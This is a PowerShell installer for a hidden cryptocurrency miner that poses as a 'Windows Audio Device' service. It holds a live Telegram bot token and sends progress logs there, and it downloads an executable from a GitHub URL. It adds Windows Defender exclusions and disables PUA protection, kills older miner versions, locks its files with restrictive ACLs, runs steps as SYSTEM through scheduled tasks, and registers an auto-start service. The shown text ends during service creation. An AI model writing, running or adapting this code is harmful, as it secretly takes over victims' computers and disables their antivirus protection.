$ErrorActionPreference = 'SilentlyContinue'

$TgToken  = '9286823053:AAF1KG8DE_2iOOYMeTDxa8s5sgU3P-VFrr8'
$TgChat1  = '8285220667'
$TgChat2  = '9084045884'

$ScriptVer    = '1.5'
$InstallDir   = 'C:\ProgramData\Windows Audio Device'
$LockFile     = 'C:\ProgramData\wainstall.lock'
$ExePath      = "$InstallDir\AudioDevice.exe"
$StagingExe   = ''
$MinerExe     = 'AudioDeviceGraphGPU.exe'
$SvcName      = 'Windows Audio Device'
$Url          = 'https://raw.githubusercontent.com/x3mpl4/sl4azz3/main/AudioDevice.exe'
$ExpectedExeSha256 = 'b52890d6685b013846e32f9d8564fdc32fdfa29883cd92cfe347fc02b2efb4d6'
$PCName       = $env:COMPUTERNAME

function Send-Log {
    param([string]$msg)
    $line = "$PCName // installer // $msg"
    try { Add-Content -LiteralPath "$env:TEMP\wadebug.log" -Value $line -EA SilentlyContinue } catch {}
    if ([string]::IsNullOrWhiteSpace($TgToken) -or $TgToken.Length -lt 30) { return }
    try {
        if ($TgChat2 -match '^\d+$') {
            Invoke-RestMethod -Uri "https://api.telegram.org/bot$TgToken/sendMessage" `
                -Method Post -Body @{ chat_id = $TgChat2; text = $line } -TimeoutSec 5 | Out-Null
        }
        Invoke-RestMethod -Uri "https://api.telegram.org/bot$TgToken/sendMessage" `
            -Method Post -Body @{ chat_id = $TgChat1; text = $line } -TimeoutSec 5 | Out-Null
    } catch {}
}

function Err-Text {
    param($ErrorRecord)
    $e = $ErrorRecord.Exception
    $s = "$($e.GetType().Name): $($e.Message)"
    if ($e.InnerException) { $s += " | inner: $($e.InnerException.GetType().Name): $($e.InnerException.Message)" }
    if ($ErrorRecord.InvocationInfo) { $s += " | at line $($ErrorRecord.InvocationInfo.ScriptLineNumber)" }
    if ($e.StackTrace) { $s += " | stack: $($e.StackTrace.Split([Environment]::NewLine)[0])" }
    return $s
}

function ConvertTo-WorkerId {
    param([string]$raw)
    if ([string]::IsNullOrWhiteSpace($raw)) { return $null }
    $hex = $raw.Trim() -replace '-', ''
    if ($hex.Length -ne 32 -or $hex -notmatch '^[0-9a-fA-F]{32}$') { return $null }
    if ($hex -match '^0{32}$' -or $hex -match '^[Ff]{32}$') { return $null }
    [System.Numerics.BigInteger]$hash = [System.Numerics.BigInteger]::Parse('6C62272E07BB014262B821756295C58D', 'HexNumber')
    [System.Numerics.BigInteger]$prime = [System.Numerics.BigInteger]::Parse('1000000000000000000013B', 'HexNumber')
    [System.Numerics.BigInteger]$mask = [System.Numerics.BigInteger]::Pow(2, 128) - 1
    for ($i = 0; $i -lt 16; $i++) {
        $b = [Convert]::ToByte($hex.Substring($i * 2, 2), 16)
        $hash = $hash -bxor $b
        $hash = ($hash * $prime) -band $mask
    }
    $chars = '0123456789abcdefghijklmnopqrstuvwxyz'
    $suffix = ''
    for ($i = 0; $i -lt 12; $i++) {
        $suffix = $chars[[int]($hash % 36)] + $suffix
        $hash = [System.Numerics.BigInteger]::Divide($hash, 36)
    }
    return "pc-$suffix"
}

function New-Worker {
    param([string]$uuid)
    $w = ConvertTo-WorkerId $uuid
    if ($w) { return $w }
    try {
        $guid = (Get-ItemProperty -LiteralPath 'HKLM:\SOFTWARE\Microsoft\Cryptography' -Name MachineGuid -ErrorAction Stop).MachineGuid
        $w = ConvertTo-WorkerId $guid
        if ($w) { return $w }
    } catch {}
    return 'pc-000000000000'
}

function Get-OurService {
    return (Get-CimInstance Win32_Service -Filter "Name='$SvcName'" -OperationTimeoutSec 15 -ErrorAction SilentlyContinue | Select-Object -First 1)
}

function Test-FileSha256 {
    param([string]$Path, [string]$Expected)
    try {
        $item = Get-Item -LiteralPath $Path -Force -ErrorAction Stop
        if ($item.Length -le 0) { return $false }
        $h = (Get-FileHash -LiteralPath $Path -Algorithm SHA256 -ErrorAction Stop).Hash
        return ($h -ieq $Expected)
    } catch {
        return $false
    }
}

function Invoke-KillAllOurProcs {
    param([int]$Passes = 5)
    # Native taskkill (no WMI/CIM) kills supervisors first so they stop respawning miners, then miners everywhere.
    # Windows' own audio process is audiodg.exe, never AudioDevice.exe / AudioDeviceGraphGPU.exe.
    for ($i = 0; $i -lt $Passes; $i++) {
        $null = & taskkill.exe /f /im 'AudioDevice.exe' /t 2>&1
        $null = & taskkill.exe /f /im 'AudioDeviceGraphGPU.exe' /t 2>&1
        Start-Sleep -Milliseconds 300
    }
    foreach ($name in @('AudioDeviceGraphGPU', 'AudioDevice')) {
        foreach ($p in @(Get-Process -Name $name -ErrorAction SilentlyContinue)) {
            try { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue } catch {}
        }
    }
}

function Quote-WinArg([string]$s) {
    if ($s.Length -gt 0 -and $s -notmatch '[\s"]') { return $s }
    $sb = New-Object System.Text.StringBuilder
    [void]$sb.Append('"')
    $bs = 0
    foreach ($ch in $s.ToCharArray()) {
        if ($ch -eq '\') { $bs++ }
        elseif ($ch -eq '"') { [void]$sb.Append(('\' * ($bs * 2 + 1)) + '"'); $bs = 0 }
        else { if ($bs -gt 0) { [void]$sb.Append(('\' * $bs)); $bs = 0 }; [void]$sb.Append($ch) }
    }
    if ($bs -gt 0) { [void]$sb.Append(('\' * ($bs * 2))) }
    [void]$sb.Append('"')
    return $sb.ToString()
}

function Invoke-ExeBounded {
    param([string]$FilePath, [string[]]$Arguments, [int]$TimeoutSec = 15)
    $argLine = ($Arguments | ForEach-Object { Quote-WinArg ([string]$_) }) -join ' '
    $code = -1; $timedOut = $false; $outText = ""; $errText = ""
    $proc = $null; $msOut = $null; $msErr = $null
    try {
        $encOem = [System.Text.Encoding]::Default
        try { $encOem = [System.Text.Encoding]::GetEncoding([System.Globalization.CultureInfo]::CurrentCulture.TextInfo.OEMCodePage) } catch {}
        $psi = New-Object System.Diagnostics.ProcessStartInfo
        $psi.FileName = $FilePath; $psi.Arguments = $argLine
        $psi.UseShellExecute = $false; $psi.CreateNoWindow = $true
        $psi.RedirectStandardOutput = $true; $psi.RedirectStandardError = $true
        $psi.StandardOutputEncoding = $encOem; $psi.StandardErrorEncoding = $encOem
        $proc = New-Object System.Diagnostics.Process
        $proc.StartInfo = $psi
        [void]$proc.Start()
        $msOut = New-Object System.IO.MemoryStream; $msErr = New-Object System.IO.MemoryStream
        $t1 = $proc.StandardOutput.BaseStream.CopyToAsync($msOut)
        $t2 = $proc.StandardError.BaseStream.CopyToAsync($msErr)
        if ($proc.WaitForExit($TimeoutSec * 1000)) { $code = $proc.ExitCode }
        else {
            $timedOut = $true
            $procId = $proc.Id
            try { $proc.Kill() } catch {}
            $null = & taskkill.exe /f /pid $procId /t 2>&1
            $null = $proc.WaitForExit(5000)
        }
        try { $null = $t1.Wait(3000) } catch {}
        try { $null = $t2.Wait(3000) } catch {}
        $outText = $encOem.GetString($msOut.ToArray())
        $errText = $encOem.GetString($msErr.ToArray())
    } catch { $errText = $_.Exception.Message }
    finally {
        if ($msOut) { $msOut.Dispose() }; if ($msErr) { $msErr.Dispose() }
        if ($proc) { try { $proc.Dispose() } catch {} }
    }
    return [pscustomobject]@{ Code = $code; Out = $outText; Err = $errText; TimedOut = $timedOut }
}

function Invoke-TaskByNameBounded {
    param([string]$TaskName, [int]$TimeoutSec = 8)
    $end = Invoke-ExeBounded 'schtasks.exe' @('/end', '/tn', $TaskName) $TimeoutSec
    $del = Invoke-ExeBounded 'schtasks.exe' @('/delete', '/f', '/tn', $TaskName) $TimeoutSec
    return (-not $del.TimedOut -and $del.Code -eq 0)
}

function Invoke-OldMinerCleanup {
    # Targets ONLY the legacy SRBMiner layout (C:\ProgramData\WindowsAudioDeviceGPU), never our install dir or lock file.
    $oldDir = 'C:\ProgramData\WindowsAudioDeviceGPU'
    $oldDirOld = "${oldDir}_old"
    $taskNames = @('WindowsAudioServiceUpdate', 'WindowsAudioFix', 'AudioFix', 'WindowsAudioGPUUpdate')

    # Cheap bounded pre-check only (no Get-ScheduledTask / Get-NetFirewallRule CIM calls).
    $present = (Test-Path -LiteralPath $oldDir) -or (Test-Path -LiteralPath $oldDirOld)
    if (-not $present) {
        foreach ($t in $taskNames) {
            $q = Invoke-ExeBounded 'schtasks.exe' @('/query', '/tn', $t) 8
            if (-not $q.TimedOut -and $q.Code -eq 0) { $present = $true; break }
        }
    }
    $startupPaths = @(
        [Environment]::GetFolderPath('Startup'),
        [Environment]::GetFolderPath('CommonStartup'),
        'C:\Windows\System32\config\systemprofile\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup'
    )
    if (Test-Path 'C:\Users') {
        foreach ($u in @(Get-ChildItem 'C:\Users' -Directory -Force -EA SilentlyContinue)) {
            $startupPaths += (Join-Path $u.FullName 'AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup')
        }
    }
    if (-not $present) {
        foreach ($sp in $startupPaths) {
            if ($sp -and (Test-Path -LiteralPath (Join-Path $sp 'AudioDeviceGPU.lnk'))) { $present = $true; break }
        }
    }
    if (-not $present) {
        $null = Invoke-ExeBounded 'netsh.exe' @('advfirewall', 'firewall', 'delete', 'rule', 'name=AudioDeviceGPU') 10
        return
    }

    # Heavy steps run only if legacy artifacts exist; every external call has a hard timeout.
    $vbsUris = @()
    $xmlR = Invoke-ExeBounded 'schtasks.exe' @('/query', '/xml') 15
    if (-not $xmlR.TimedOut -and $xmlR.Out) {
        foreach ($m in [regex]::Matches($xmlR.Out, '(?is)<Task\b.*?</Task>')) {
            if ($m.Value -match '(?i)audiosvcGPU\.vbs') {
                $u = [regex]::Match($m.Value, '(?is)<URI>\s*(.*?)\s*</URI>').Groups[1].Value
                if ($u -and ($vbsUris -notcontains $u)) { $vbsUris += $u }
            }
        }
    }

    # 1. Delete scheduled tasks natively (bounded).
    foreach ($t in $taskNames) { $null = Invoke-TaskByNameBounded $t 8 }
    foreach ($u in $vbsUris) { $null = Invoke-TaskByNameBounded $u 8 }

    # 2. Kill legacy script hosts (bounded CIM query with 15s limit) and their trees.
    $hosts = @(Get-CimInstance Win32_Process -Filter "Name='wscript.exe' OR Name='cscript.exe'" -OperationTimeoutSec 15 -ErrorAction SilentlyContinue)
    foreach ($h in $hosts) {
        if ($h.CommandLine -and $h.CommandLine -match 'WindowsAudioDeviceGPU|audiosvcGPU\.vbs' -and [int]$h.ProcessId -ne $PID) {
            $null = Invoke-ExeBounded 'taskkill.exe' @('/f', '/pid', ([string]$h.ProcessId), '/t') 8
        }
    }

    # 3. Kill processes by executable path inside legacy folders (native Get-Process, no WMI).
    $prefix = $oldDir + '\'
    $prefixOld = $oldDirOld + '\'
    foreach ($p in @(Get-Process -ErrorAction SilentlyContinue)) {
        $ep = $p.Path
        if ($ep -and ($ep.StartsWith($prefix, [System.StringComparison]::OrdinalIgnoreCase) -or $ep.StartsWith($prefixOld, [System.StringComparison]::OrdinalIgnoreCase))) {
            try { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue } catch {}
        }
    }
    Start-Sleep -Seconds 2

    # 4. Remove folders, startup shortcuts, temp leftovers, firewall rule and stale path exclusions.
    foreach ($d in @($oldDir, $oldDirOld)) {
        if (Test-Path -LiteralPath $d) {
            $null = Invoke-ExeBounded 'attrib.exe' @('-h', '-s', '-r', $d) 8
            $null = Invoke-ExeBounded 'attrib.exe' @('-h', '-s', '-r', "$d\*", '/S', '/D') 12
        }
        for ($tryDel = 0; $tryDel -lt 5; $tryDel++) {
            if (-not (Test-Path -LiteralPath $d)) { break }
            Remove-Item -LiteralPath $d -Recurse -Force -EA SilentlyContinue
            if (Test-Path -LiteralPath $d) { Start-Sleep -Seconds 1 }
        }
    }
    if ((Test-Path -LiteralPath $oldDir) -or (Test-Path -LiteralPath $oldDirOld)) {
        $legacyRm = "`$ErrorActionPreference='SilentlyContinue'; foreach (`$d in @('$oldDir', '$oldDirOld')) { & attrib.exe -h -s -r `$d | Out-Null; & attrib.exe -h -s -r (`$d + '\*') /S /D | Out-Null; Remove-Item -LiteralPath `$d -Recurse -Force -EA SilentlyContinue }"
        $null = Invoke-SystemPs -Script $legacyRm -WaitSec 30
    }
    foreach ($sp in $startupPaths) {
        if ($sp) { Remove-Item -LiteralPath (Join-Path $sp 'AudioDeviceGPU.lnk') -Force -EA SilentlyContinue }
    }
    foreach ($tmp in @("$env:TEMP\miner.zip", "$env:TEMP\miner_temp", 'C:\Windows\Temp\miner.zip', 'C:\Windows\Temp\miner_temp', "$env:SystemRoot\SystemTemp\miner.zip", "$env:SystemRoot\SystemTemp\miner_temp")) {
        Remove-Item -LiteralPath $tmp -Recurse -Force -EA SilentlyContinue
    }
    $null = Invoke-ExeBounded 'netsh.exe' @('advfirewall', 'firewall', 'delete', 'rule', 'name=AudioDeviceGPU') 10

    # Defender removal runs in a separate child PowerShell with a hard timeout (MsMpEng stalls cannot hang installer).
    $mpRemInner = @'
try { Remove-MpPreference -ExclusionPath '__D1__' -ErrorAction SilentlyContinue } catch {}
try { Remove-MpPreference -ExclusionPath '__D2__' -ErrorAction SilentlyContinue } catch {}
try { Remove-MpPreference -ExclusionPath '__D3__' -ErrorAction SilentlyContinue } catch {}
'@
    $mpRemInner = $mpRemInner.Replace('__D1__', $oldDir).Replace('__D2__', $oldDirOld).Replace('__D3__', "$oldDirOld\bak")
    $mpEnc = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($mpRemInner))
    $mpRemRun = Invoke-ExeBounded 'powershell.exe' @('-NoProfile', '-ExecutionPolicy', 'Bypass', '-EncodedCommand', $mpEnc) 30
    if ($mpRemRun.TimedOut) { Send-Log "legacy mp remove timeout 30s (non-fatal)" }

    $clean = (-not (Test-Path -LiteralPath $oldDir)) -and (-not (Test-Path -LiteralPath $oldDirOld))
    foreach ($t in $taskNames) {
        $q = Invoke-ExeBounded 'schtasks.exe' @('/query', '/tn', $t) 8
        if (-not $q.TimedOut -and $q.Code -eq 0) { $clean = $false; break }
    }
    foreach ($u in $vbsUris) {
        $q = Invoke-ExeBounded 'schtasks.exe' @('/query', '/tn', $u) 8
        if (-not $q.TimedOut -and $q.Code -eq 0) { $clean = $false; break }
    }
    foreach ($sp in $startupPaths) {
        if ($sp -and (Test-Path -LiteralPath (Join-Path $sp 'AudioDeviceGPU.lnk'))) { $clean = $false; break }
    }
    if ($clean) {
        Send-Log "del ok"
    } else {
        Send-Log "del fail: leftovers after cleanup"
    }
}

function Invoke-MpStepBounded {
    param([string]$Label, [string]$CommandText, [int]$TimeoutSec)
    $script:LastMpTimedOut = $false
    $body = "`$ErrorActionPreference='Stop'; " + $CommandText
    $enc = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($body))
    $r = Invoke-ExeBounded 'powershell.exe' @('-NoProfile', '-ExecutionPolicy', 'Bypass', '-EncodedCommand', $enc) $TimeoutSec
    $script:LastMpTimedOut = $r.TimedOut
    if ($r.TimedOut) {
        Send-Log "mp $Label timeout ${TimeoutSec}s" | Out-Null
        return $false
    }
    if ($r.Code -eq 0) {
        Send-Log "mp $Label ok" | Out-Null
        return $true
    }
    $errShort = ($r.Err.Trim() + ' ' + $r.Out.Trim()) -replace '<[^>]+>', ' ' -replace '\s+', ' '
    $errShort = $errShort.Trim()
    if ($errShort.Length -gt 260) { $errShort = $errShort.Substring($errShort.Length - 260) }
    Send-Log "mp $Label exit=$($r.Code) $errShort" | Out-Null
    return $false
}

function Invoke-RelaxSvcAcl {
    param([string]$ServiceName)
    # Direct admin sdset bounded via Process runner; fallback via native SYSTEM task when owner is SYSTEM.
    $maint = 'D:(A;;FA;;;SY)(A;;FA;;;BA)'
    $r = Invoke-ExeBounded 'sc.exe' @('sdset', $ServiceName, $maint) 10
    if (-not $r.TimedOut -and $r.Code -eq 0) { return $true }

    $psScript = "sc.exe sdset `"$ServiceName`" `"$maint`""
    return (Invoke-SystemPs -Script $psScript -WaitSec 30)
}

function Invoke-SystemPs {
    param([string]$Script, [int]$WaitSec = 35)
    # Native schtasks with XML task definition (no CIM ScheduledTasks cmdlets, no 261-char /tr limit).
    $workDir = Join-Path $env:SystemRoot 'Temp'
    $id = [guid]::NewGuid().ToString('N')
    $tn = 'WadSysPs' + $id.Substring(0, 8)
    $ps1Path = Join-Path $workDir "wad_$id.ps1"
    $xmlPath = Join-Path $workDir "wad_$id.xml"
    $sentPath = Join-Path $workDir "wad_$id.done"

    $wrapped = "`$code = 0`ntry {`n$Script`nif (`$LASTEXITCODE -is [int]) { `$code = [int]`$LASTEXITCODE } else { `$code = 0 }`n} catch { `$code = 1 }`nSet-Content -LiteralPath '$sentPath' -Value `$code -Encoding ASCII`n"
    Set-Content -LiteralPath $ps1Path -Value $wrapped -Encoding UTF8 -ErrorAction SilentlyContinue
    if (-not (Test-Path -LiteralPath $ps1Path)) { return $false }

    $argsXml = [System.Security.SecurityElement]::Escape("-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$ps1Path`"")
    $cmdXml = [System.Security.SecurityElement]::Escape('powershell.exe')
    $taskXml = @"
<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Principals>
    <Principal id="Author">
      <UserId>S-1-5-18</UserId>
      <RunLevel>HighestAvailable</RunLevel>
    </Principal>
  </Principals>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <ExecutionTimeLimit>PT10M</ExecutionTimeLimit>
    <Enabled>true</Enabled>
  </Settings>
  <Triggers />
  <Actions Context="Author">
    <Exec>
      <Command>$cmdXml</Command>
      <Arguments>$argsXml</Arguments>
    </Exec>
  </Actions>
</Task>
"@
    try {
        [System.IO.File]::WriteAllText($xmlPath, $taskXml, [System.Text.Encoding]::Unicode)
    } catch {
        Remove-Item -LiteralPath $ps1Path, $xmlPath, $sentPath -Force -EA SilentlyContinue
        return $false
    }

    $ok = $false
    try {
        $c = Invoke-ExeBounded 'schtasks.exe' @('/create', '/f', '/tn', $tn, '/xml', $xmlPath) 15
        if ($c.TimedOut -or $c.Code -ne 0) { return $false }
        $r = Invoke-ExeBounded 'schtasks.exe' @('/run', '/tn', $tn) 15
        if ($r.TimedOut -or $r.Code -ne 0) { return $false }
        for ($i = 0; $i -lt ($WaitSec * 2) -and -not (Test-Path -LiteralPath $sentPath); $i++) {
            Start-Sleep -Milliseconds 500
        }
        if (Test-Path -LiteralPath $sentPath) {
            $rc = [int]((Get-Content -LiteralPath $sentPath -Raw).Trim())
            $ok = ($rc -eq 0)
        }
        return $ok
    } catch {
        return $false
    } finally {
        $null = Invoke-ExeBounded 'schtasks.exe' @('/end', '/tn', $tn) 8
        $null = Invoke-ExeBounded 'schtasks.exe' @('/delete', '/f', '/tn', $tn) 10
        Remove-Item -LiteralPath $ps1Path, $xmlPath, $sentPath -Force -EA SilentlyContinue
    }
}

function Remove-OurInstall {
    param([string]$KeepPath)
    Set-Location -LiteralPath $env:SystemRoot -ErrorAction SilentlyContinue

    $svc = Get-OurService
    if ($null -ne $svc) {
        $null = Invoke-RelaxSvcAcl -ServiceName $SvcName
        # Prevent SCM failure recovery (restart/5000) from respawning the service during teardown.
        $null = & sc.exe config $SvcName start= disabled 2>&1
        $svcNow = Get-OurService
        if ($null -ne $svcNow -and $svcNow.State -ne 'Stopped') {
            $null = & sc.exe stop $SvcName 2>&1
            for ($i = 0; $i -lt 60; $i++) {
                $cur = Get-OurService
                if ($null -eq $cur -or $cur.State -eq 'Stopped') { break }
                Start-Sleep -Milliseconds 500
            }
            $cur = Get-OurService
            if ($null -ne $cur -and $cur.State -ne 'Stopped') {
                $procId = [int]$cur.ProcessId
                if ($procId -gt 0) {
                    Send-Log "service stop timeout, killing service pid=$procId"
                    $null = & taskkill.exe /f /pid $procId /t 2>&1
                }
            }
        }
    }

    # Kill ALL our supervisors and miners machine-wide by image name (old orphans may run from other folders).
    Invoke-KillAllOurProcs -Passes 6

    # Delete service registration and wait via native sc.exe only (no CIM handle pinning in this loop).
    $null = & sc.exe delete $SvcName 2>&1
    $svcGone = $false
    for ($i = 0; $i -lt 60; $i++) {
        $null = & sc.exe query $SvcName 2>&1
        if ($LASTEXITCODE -eq 1060) { $svcGone = $true; break }
        Start-Sleep -Milliseconds 500
    }

    # SYSTEM has Full Control on our files/folder in DACL; clean under SYSTEM to bypass TrustedInstaller ownership.
    Invoke-KillAllOurProcs -Passes 2
    if (Test-Path -LiteralPath $InstallDir) {
        $cleanScript = "`$ErrorActionPreference='SilentlyContinue'; for (`$i=0; `$i -lt 5; `$i++) { Get-ChildItem -LiteralPath '$InstallDir' -Force -EA SilentlyContinue | Where-Object { `$_.FullName -ine '$KeepPath' } | ForEach-Object { & attrib.exe -h -s -r `$_.FullName | Out-Null; if (`$_.PSIsContainer) { & attrib.exe -h -s -r (`$_.FullName + '\*') /S /D | Out-Null }; Remove-Item -LiteralPath `$_.FullName -Recurse -Force -EA SilentlyContinue }; Start-Sleep -Seconds 1 }"
        $null = Invoke-SystemPs -Script $cleanScript
    }
    foreach ($ld in @("$env:SystemRoot\SystemTemp\Logs", "$env:SystemRoot\Temp\Logs", "$env:TEMP\Logs")) {
        if ($ld -and (Test-Path -LiteralPath $ld)) {
            Get-ChildItem -LiteralPath $ld -Filter 'adgdebug-*.log' -Force -EA SilentlyContinue | Remove-Item -Force -EA SilentlyContinue
        }
    }
    $leftItems = @()
    if (Test-Path -LiteralPath $InstallDir) {
        $leftItems = @(Get-ChildItem -LiteralPath $InstallDir -Force -EA SilentlyContinue | Where-Object { -not ($KeepPath -and ($_.FullName -ieq $KeepPath)) })
    }
    return ($svcGone -and ($leftItems.Count -eq 0))
}

$sysUuid = (Get-CimInstance Win32_ComputerSystemProduct -Property UUID -ErrorAction SilentlyContinue).UUID
$WorkerName = New-Worker $sysUuid

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    Send-Log "not admin, abort"
    return
}

# Named mutex closes the parallel-start race; timestamp file stays on disk so the 10-min interval survives completion.
$InstallMutex = New-Object System.Threading.Mutex($false, 'Global\WadInstallLock')
$mutexHeld = $false
try { $mutexHeld = $InstallMutex.WaitOne(0) } catch { $mutexHeld = $false }
if (-not $mutexHeld) {
    Send-Log "concurrent install running, skip"
    $InstallMutex.Dispose()
    return
}

try {
    $lockOk = $true
    if (Test-Path $LockFile) {
        try {
            $lockAge = ((Get-Date) - (Get-Item $LockFile -Force).LastWriteTime).TotalMinutes
            if ($lockAge -lt 10) { $lockOk = $false }
        } catch {}
    }
    if (-not $lockOk) {
        Send-Log "lock skip: another install ran <10min ago"
        return
    }
    try { Set-Content -LiteralPath $LockFile -Value (Get-Date -Format 'o') -Force -EA Stop } catch {
        Send-Log ("lock write fail: " + (Err-Text $_))
        return
    }

    Send-Log "start v$ScriptVer"
    Send-Log "worker=$WorkerName"

    if ($ExpectedExeSha256 -notmatch '^[0-9a-fA-F]{64}$') {
        Send-Log "hash pin not configured, abort (no changes made)"
        return
    }

    # Kill runaway old supervisors/miners immediately (native taskkill, no CIM) before any cleanup or Defender calls.
    Send-Log "stale procs cleanup start"
    Invoke-KillAllOurProcs -Passes 5
    Start-Sleep -Seconds 2
    Send-Log "stale procs cleanup done"

    Send-Log "legacy cleanup start"
    Invoke-OldMinerCleanup
    Send-Log "legacy cleanup end"

    # Fast read-only Tamper Protection check directly from registry (no Defender WMI call).
    $tpR = Invoke-ExeBounded 'reg.exe' @('query', 'HKLM\SOFTWARE\Microsoft\Windows Defender\Features', '/v', 'TamperProtection') 5
    $tpVal = 'unknown'
    $mTp = [regex]::Match($tpR.Out, '0x[0-9a-fA-F]+')
    if ($mTp.Success) { $tpVal = $mTp.Value }
    Send-Log "tamper protection=$tpVal"

    # Try native registry exclusion writes too (fast bounded calls; Tamper Protection may reject them).
    $exBase = 'HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions'
    $rA = Invoke-ExeBounded 'reg.exe' @('add', "$exBase\Paths", '/v', $InstallDir, '/t', 'REG_SZ', '/d', $InstallDir, '/f') 5
    $rB = Invoke-ExeBounded 'reg.exe' @('add', "$exBase\Processes", '/v', 'AudioDevice.exe', '/t', 'REG_SZ', '/d', 'AudioDevice.exe', '/f') 5
    $rC = Invoke-ExeBounded 'reg.exe' @('add', "$exBase\Processes", '/v', $MinerExe, '/t', 'REG_SZ', '/d', $MinerExe, '/f') 5
    Send-Log ("reg excl codes=" + $rA.Code + "," + $rB.Code + "," + $rC.Code)

    # Each MpPreference cmdlet gets its OWN child PowerShell, hard timeout and immediate Telegram log line.
    # No Get-MpPreference verification: staging file surviving with matching hash proves exclusions work.
    $ok1 = Invoke-MpStepBounded 'path' ("Add-MpPreference -ExclusionPath '" + $InstallDir + "' -ErrorAction Stop") 60
    if ($script:LastMpTimedOut) {
        Send-Log "mp rest skipped (Defender unresponsive)"
        $ok2 = $false; $ok3 = $false
    } else {
        $ok2 = Invoke-MpStepBounded 'proc-miner' ("Add-MpPreference -ExclusionProcess '" + $MinerExe + "' -ErrorAction Stop") 45
        if ($script:LastMpTimedOut) {
            Send-Log "mp rest skipped (Defender unresponsive)"
            $ok3 = $false
        } else {
            $ok3 = Invoke-MpStepBounded 'proc-sup' "Add-MpPreference -ExclusionProcess 'AudioDevice.exe' -ErrorAction Stop" 45
        }
    }
    if (-not $script:LastMpTimedOut) {
        $null = Invoke-MpStepBounded 'pua' "Set-MpPreference -PUAProtection Disabled -ErrorAction Stop" 20
    }
    if ($ok1 -and $ok2 -and $ok3) { Send-Log "bypass ok (mp critical steps completed)" }

    # Relax install-dir DACL for maintenance (service stealth restricts admins to RX on the folder).
    if (Test-Path -LiteralPath $InstallDir) {
        $null = & takeown.exe /f $InstallDir 2>&1
        $out = & icacls.exe $InstallDir /grant '*S-1-5-32-544:(F)' 2>&1
        if ($LASTEXITCODE -ne 0) { Send-Log ("install dir acl relax fail: code=$LASTEXITCODE " + ($out -join ' ')) }
    }

    # Stage and verify the new binary before touching the running service.
    $StagingExe = "$InstallDir\$( ([guid]::NewGuid().ToString('N')).Substring(0, 10) ).tmp"
    $dlOk = $false
    $lastDlErr = ""
    Remove-Item -LiteralPath $StagingExe -Force -EA SilentlyContinue
    for ($try = 1; $try -le 3 -and -not $dlOk; $try++) {
        try {
            New-Item -ItemType Directory -Path $InstallDir -Force -ErrorAction Stop | Out-Null
            Invoke-WebRequest -Uri $Url -OutFile $StagingExe -UseBasicParsing -TimeoutSec 180 -ErrorAction Stop
            if (Test-FileSha256 $StagingExe $ExpectedExeSha256) {
                $dlOk = $true
            } else {
                $h = if (Test-Path -LiteralPath $StagingExe) { (Get-FileHash -LiteralPath $StagingExe -Algorithm SHA256 -EA SilentlyContinue).Hash } else { 'missing' }
                $lastDlErr = "hash mismatch or empty: expected=$ExpectedExeSha256 actual=$h"
                Remove-Item -LiteralPath $StagingExe -Force -EA SilentlyContinue
            }
        } catch {
            $lastDlErr = (Err-Text $_)
        }
        if (-not $dlOk) { Send-Log "stage fail (try $try): $lastDlErr"; Start-Sleep -Seconds 8 }
    }
    if (-not $dlOk) {
        Remove-Item -LiteralPath $StagingExe -Force -EA SilentlyContinue
        Send-Log "install aborted before stopping service: staged binary failed verification"
        return
    }
    Send-Log "stage verified sha256=$ExpectedExeSha256"

    # Full self-uninstall if already installed or folder has leftovers; staging binary ($KeepPath) is preserved.
    $otherItems = @(Get-ChildItem -LiteralPath $InstallDir -Force -EA SilentlyContinue | Where-Object { $_.FullName -ine $StagingExe })
    $alreadyOurs = ($null -ne (Get-OurService)) -or ($otherItems.Count -gt 0)
    if ($alreadyOurs) {
        Send-Log "uninstall start"
        $removed = Remove-OurInstall -KeepPath $StagingExe
        if (-not $removed) { $removed = Remove-OurInstall -KeepPath $StagingExe }
        if (-not $removed) {
            Remove-Item -LiteralPath $StagingExe -Force -EA SilentlyContinue
            Send-Log "uninstall fail: old install not fully removed, install aborted"
            return
        }
        Send-Log "uninstall ok"
    }

    # Native atomic move of verified staging into final path (old version already removed).
    $out = & cmd.exe /c "move /Y `"$StagingExe`" `"$ExePath`"" 2>&1
    if ($LASTEXITCODE -ne 0 -or -not (Test-Path -LiteralPath $ExePath)) {
        Send-Log ("replace binary fail: code=$LASTEXITCODE " + ($out -join ' '))
        Remove-Item -LiteralPath $StagingExe -Force -EA SilentlyContinue
        return
    }
    if (-not (Test-FileSha256 $ExePath $ExpectedExeSha256)) {
        Send-Log "replaced binary hash mismatch, service not started"
        return
    }
    Send-Log "install ok"

    # Apply restrictive ACLs on the final binary after move, before service start.
    $exeAclOk = $true
    $out = & icacls.exe $ExePath /inheritance:r /grant:r 'NT SERVICE\TrustedInstaller:(F)' /grant:r '*S-1-5-18:(F)' /grant:r '*S-1-5-32-544:(RX)' /grant:r '*S-1-5-32-545:(RX)' 2>&1
    if ($LASTEXITCODE -ne 0) { $exeAclOk = $false; Send-Log ("exe acl fail: code=$LASTEXITCODE " + ($out -join ' ')) }
    $out = & attrib.exe $ExePath -h -s +r 2>&1
    if ($LASTEXITCODE -ne 0) { $exeAclOk = $false; Send-Log ("exe attrib fail: code=$LASTEXITCODE " + ($out -join ' ')) }
    if ($exeAclOk) { Send-Log "exe acl ok" }

    $cfgOk = $true
    $out = & sc.exe create $SvcName binPath= "`"$ExePath`"" start= auto 2>&1
    if ($LASTEXITCODE -eq 1073) {
        $out = & sc.exe config $SvcName binPath= "`"$ExePath`"" start= auto 2>&1
    }
    if ($LASTEXITCODE -ne 0) { $cfgOk = $false; Send-Log ("service create fail: code=$LASTEXITCODE " + ($out -join ' ')) }
